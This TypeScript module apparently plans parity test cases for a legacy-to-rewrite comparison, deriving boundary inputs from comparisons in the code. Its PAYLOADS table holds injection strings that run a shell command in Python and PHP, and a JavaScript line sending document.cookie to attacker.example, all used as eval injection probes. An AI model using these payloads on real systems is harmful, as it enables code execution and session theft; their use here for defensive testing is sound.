import { collectFunctions, walk, type Dialect, type Expr, type Stmt } from '@/lib/lang';
import type { Json, LocalizedText, ParityCase, ProjectAnalysis, SkippedFunction } from '@/lib/types';

/**
 * Decides what the parity runner executes: the curated scenarios of a project, plus boundary cases
 * read off the code itself. Every comparison between an input and a fixed value marks a place where
 * the behaviour changes, so the inputs just below, on and just above that value are the ones worth
 * running through both versions.
 *
 * A boundary only shows when the other inputs let the code reach it. Given a way to try the legacy
 * version (`Rehearse`), the planner picks the starting arguments under which the probes of one
 * boundary send the code down different branches, and leaves out boundaries it cannot make matter.
 */

export interface CasePlan {
  cases: ParityCase[];
  skipped: SkippedFunction[];
}

/** What the legacy version does with some arguments: the route it takes through its branches, as text, and the calls it makes to other project functions. */
export interface Rehearsal {
  route: string;
  calls: Array<{ functionName: string; args: Json[] }>;
}

export type Rehearse = (file: string, functionName: string, args: Json[]) => Rehearsal;

const MAX_GENERATED = 9;
const MAX_STARTS = 24;
const EQUALITY = new Set(['==', '!=', '===', '!==']);
const ORDERING = new Set(['<', '<=', '>', '>=']);
/** Conversions that do not change which input a comparison is about. */
const TRANSPARENT = new Set(['toInt', 'toFloat', 'toStr', 'lower', 'upper', 'trim']);
const COLLECTION_READERS = new Set(['len', 'sum', 'join', 'push']);

/** What attackers put where a number is expected, in the language eval() would run it as. */
const PAYLOADS: Record<Dialect, string> = {
  py: "__import__('os').system('id')",
  php: "system('id')",
  js: "fetch('https://attacker.example/?c=' + document.cookie)",
};

/** An input of the function: a parameter, or one field of a record parameter. */
interface Slot {
  param: number;
  key: string | null;
}

interface Probe {
  slot: Slot;
  value: Json;
  near: number | string;
}

interface Profile {
  texts: string[];
  numbers: number[];
  fields: Map<string, Json>;
  iterated: boolean;
}

const clone = <T extends Json>(value: T): T => structuredClone(value);
const isRecord = (value: Json | undefined): value is { [key: string]: Json } => typeof value === 'object' && value !== null && !Array.isArray(value);
const tidy = (value: number): number => Number(value.toFixed(6));

function slotOf(e: Expr, params: string[]): Slot | null {
  if (e.k === 'builtin' && TRANSPARENT.has(e.name) && e.args[0]) return slotOf(e.args[0], params);
  const at = (name: string, key: string | null): Slot | null => {
    const param = params.indexOf(name);
    return param < 0 ? null : { param, key };
  };
  if (e.k === 'var') return at(e.name, null);
  if (e.k === 'member' && e.obj.k === 'var') return at(e.obj.name, e.prop);
  if (e.k === 'index' && e.obj.k === 'var' && e.key.k === 'str') return at(e.obj.name, e.key.value);
  return null;
}

function literalOf(e: Expr, constants: Map<string, number>): number | string | null {
  if (e.k === 'num' || e.k === 'str') return e.value;
  if (e.k === 'unary' && e.op === '-' && e.arg.k === 'num') return -e.arg.value;
  return e.k === 'var' ? (constants.get(e.name) ?? null) : null;
}

/** Numeric constants declared at the top level of any file: thresholds usually live there. */
function numericConstants(analysis: ProjectAnalysis): Map<string, number> {
  const constants = new Map<string, number>();
  for (const file of analysis.parsed) {
    for (const stmt of file.body) {
      if (stmt.k !== 'assign' || stmt.op !== '=' || stmt.target.k !== 'var') continue;
      const value = literalOf(stmt.value, constants);
      if (typeof value === 'number' && !constants.has(stmt.target.name)) constants.set(stmt.target.name, value);
    }
  }
  return constants;
}

function study(body: Stmt[], params: string[], constants: Map<string, number>): { probes: Probe[]; profiles: Profile[]; evaluates: boolean } {
  const probes: Probe[] = [];
  const profiles: Profile[] = params.map(() => ({ texts: [], numbers: [], fields: new Map(), iterated: false }));
  let evaluates = false;

  const note = (slot: Slot, sample: Json): void => {
    const profile = profiles[slot.param];
    if (slot.key !== null) {
      if (!profile.fields.has(slot.key) || profile.fields.get(slot.key) === 1) profile.fields.set(slot.key, sample);
    } else if (typeof sample === 'string') profile.texts.push(sample);
    else if (typeof sample === 'number') profile.numbers.push(sample);
  };

  const comparison = (op: string, input: Expr, fixed: Expr): void => {
    const slot = slotOf(input, params);
    const literal = slot ? literalOf(fixed, constants) : null;
    if (!slot || literal === null) return;
    if (typeof literal === 'string') {
      if (!EQUALITY.has(op)) return;
      note(slot, literal);
      probes.push({ slot, value: literal, near: literal }, { slot, value: 'other', near: literal });
      return;
    }
    note(slot, literal);
    const step = Number.isInteger(literal) ? 1 : 0.01;
    for (const value of [literal - step, literal, literal + step]) probes.push({ slot, value: tidy(value), near: literal });
  };

  walk(body, {
    stmt: (s) => {
      if (s.k !== 'foreach') return;
      const slot = slotOf(s.iter, params);
      if (slot && slot.key === null) profiles[slot.param].iterated = true;
    },
    expr: (e) => {
      if (e.k === 'builtin') {
        if (e.name === 'eval') evaluates = true;
        const first = e.args[0];
        if (COLLECTION_READERS.has(e.name) && first?.k === 'var' && params.includes(first.name)) profiles[params.indexOf(first.name)].iterated = true;
      } else if (e.k === 'member' || e.k === 'index') {
        const slot = slotOf(e, params);
        if (slot && slot.key !== null && !profiles[slot.param].fields.has(slot.key)) profiles[slot.param].fields.set(slot.key, 1);
      } else if (e.k === 'binary' && (EQUALITY.has(e.op) || ORDERING.has(e.op))) {
        comparison(e.op, e.left, e.right);
        comparison(e.op, e.right, e.left);
      }
    },
  });
  return { probes, profiles, evaluates };
}

/** A plausible argument for a parameter nobody wrote a scenario for. */
function inferArg(profile: Profile): Json {
  if (profile.fields.size > 0) return Object.fromEntries(profile.fields);
  if (profile.iterated) return [];
  if (profile.texts.length > 0) return profile.texts[0];
  return profile.numbers.length > 0 ? profile.numbers[0] : 1;
}

function withProbe(base: Json[], probe: Probe): Json[] | null {
  const args = clone(base);
  const { param, key } = probe.slot;
  if (key === null) args[param] = probe.value;
  else {
    const record = args[param];
    if (!isRecord(record)) return null;
    record[key] = probe.value;
  }
  return args;
}

/** Probes that ask the same question: one threshold of one input, or the text branches of one input. */
function groupProbes(probes: Probe[]): Probe[][] {
  const groups = new Map<string, Probe[]>();
  for (const probe of probes) {
    const id = `${probe.slot.param}|${probe.slot.key}|${typeof probe.near === 'number' ? probe.near : 'text'}`;
    const group = groups.get(id) ?? [];
    if (!group.some((p) => p.value === probe.value)) group.push(probe);
    groups.set(id, group);
  }
  return [...groups.values()];
}

interface Staged {
  probe: Probe;
  args: Json[];
}

/**
 * Arguments for one group of probes. Without a way to try the code, the first starting point is used.
 * Otherwise every starting point is tried, also with one other input moved to one of its own probe
 * values, and the one under which the probes take the most different routes wins; none is returned when
 * they all take the same one.
 */
function stage(group: Probe[], bases: Json[][], others: Probe[], routeOf: ((args: Json[]) => string) | null): Staged[] {
  const variants = (base: Json[]): Staged[] =>
    group.flatMap((probe) => {
      const args = withProbe(base, probe);
      return args ? [{ probe, args }] : [];
    });
  if (!routeOf) return variants(bases[0]);

  const starts = [...bases];
  for (const base of bases) {
    for (const other of others) {
      const moved = starts.length < MAX_STARTS ? withProbe(base, other) : null;
      if (moved) starts.push(moved);
    }
  }
  // a threshold has two sides; text branches can each go their own way
  const enough = typeof group[0].near === 'number' ? 2 : group.length;
  let best: Staged[] = [];
  let spread = 1;
  for (const start of starts) {
    const staged = variants(start);
    const distinct = new Set(staged.map((s) => routeOf(s.args))).size;
    if (distinct > spread) {
      best = staged;
      spread = distinct;
    }
    if (spread >= enough) break;
  }
  return best;
}

const looksArithmetic = (text: string): boolean => /\d/.test(text) && /^[\d\s.+\-*/%()]+$/.test(text) && /[+\-*/%]/.test(text);

/** Replaces the first calculator-style text in the arguments. Returns false when there is none. */
function plant(value: Json, payload: string, set: (next: Json) => void): boolean {
  if (typeof value === 'string') {
    if (!looksArithmetic(value)) return false;
    set(payload);
    return true;
  }
  if (Array.isArray(value)) return value.some((item, i) => plant(item, payload, (next) => (value[i] = next)));
  if (isRecord(value)) return Object.keys(value).some((key) => plant(value[key], payload, (next) => (value[key] = next)));
  return false;
}

const show = (value: Json): string => (typeof value === 'string' ? `"${value}"` : String(value));

function edgeName(params: string[], probe: Probe): LocalizedText {
  const label = params[probe.slot.param] + (probe.slot.key === null ? '' : `.${probe.slot.key}`);
  if (typeof probe.near === 'string') {
    return { en: `Branch: ${label} = ${show(probe.value)}`, id: `Cabang: ${label} = ${show(probe.value)}` };
  }
  return {
    en: `Boundary: ${label} = ${show(probe.value)} (threshold ${probe.near})`,
    id: `Batas: ${label} = ${show(probe.value)} (ambang ${probe.near})`,
  };
}

export function planCases(analysis: ProjectAnalysis, rehearse?: Rehearse): CasePlan {
  const cases: ParityCase[] = [];
  const skipped: SkippedFunction[] = [];
  const constants = numericConstants(analysis);
  const scenarios = analysis.project.scenarios ?? [];

  // real arguments beat invented ones: note what the curated scenarios pass down to the functions they call
  const observed = new Map<string, { args: Json[]; during: string }>();
  if (rehearse) {
    for (const scenario of scenarios) {
      for (const call of rehearse(scenario.file, scenario.functionName, scenario.args).calls) {
        if (!observed.has(call.functionName)) observed.set(call.functionName, { args: call.args, during: scenario.functionName });
      }
    }
  }

  for (const file of analysis.files) {
    const parsed = analysis.parsed.find((p) => p.path === file.path);
    if (!parsed) continue;
    const declared = collectFunctions(parsed.body);
    for (const fn of file.functions) {
      const node = declared.find((d) => d.name === fn.name);
      if (!fn.pure || !node) {
        skipped.push({ file: file.path, functionName: fn.name, reason: fn.impureReason ?? 'The function could not be parsed completely.' });
        continue;
      }
      const seen = new Set<string>();
      const add = (tag: string, kind: ParityCase['kind'], name: LocalizedText, args: Json[], curated: boolean): boolean => {
        const key = JSON.stringify(args);
        if (seen.has(key)) return false;
        seen.add(key);
        cases.push({ id: `${file.path}::${fn.name}::${tag}`, file: file.path, functionName: fn.name, name, kind, args, curated });
        return true;
      };

      const curated = scenarios.filter((s) => s.file === file.path && s.functionName === fn.name);
      curated.forEach((s, i) => add(`c${i + 1}`, s.kind, s.name, clone(s.args), true));

      const { probes, profiles, evaluates } = study(node.body, fn.params, constants);
      const seenCall = observed.get(fn.name);
      const typical = seenCall && seenCall.args.length === fn.params.length ? seenCall : null;
      const fill = (args: Json[]): Json[] => fn.params.map((_, i) => args[i] ?? inferArg(profiles[i]));
      const bases = curated.length > 0 ? curated.map((s) => fill(s.args)) : [fill(typical?.args ?? [])];
      if (curated.length === 0) {
        const name = typical
          ? { en: `Input seen while running ${typical.during}()`, id: `Input yang teramati saat menjalankan ${typical.during}()` }
          : { en: 'Typical input', id: 'Input tipikal' };
        add('n1', 'normal', name, clone(bases[0]), false);
      }

      const routeOf = rehearse ? (args: Json[]): string => rehearse(file.path, fn.name, args).route : null;
      let generated = 0;
      for (const group of groupProbes(probes)) {
        const { param, key } = group[0].slot;
        const others = probes.filter((p) => p.slot.param !== param || p.slot.key !== key);
        for (const { probe, args } of stage(group, bases, others, routeOf)) {
          if (generated < MAX_GENERATED && add(`e${generated + 1}`, 'edge', edgeName(fn.params, probe), args, false)) generated++;
        }
      }

      if (evaluates) {
        const args = clone(bases[0]);
        if (plant(args, PAYLOADS[parsed.dialect], () => undefined)) {
          add('s1', 'security', { en: 'Injection probe: code where a number is expected', id: 'Uji injeksi: kode di tempat yang seharusnya angka' }, args, false);
        }
      }
    }
  }
  return { cases, skipped };
}
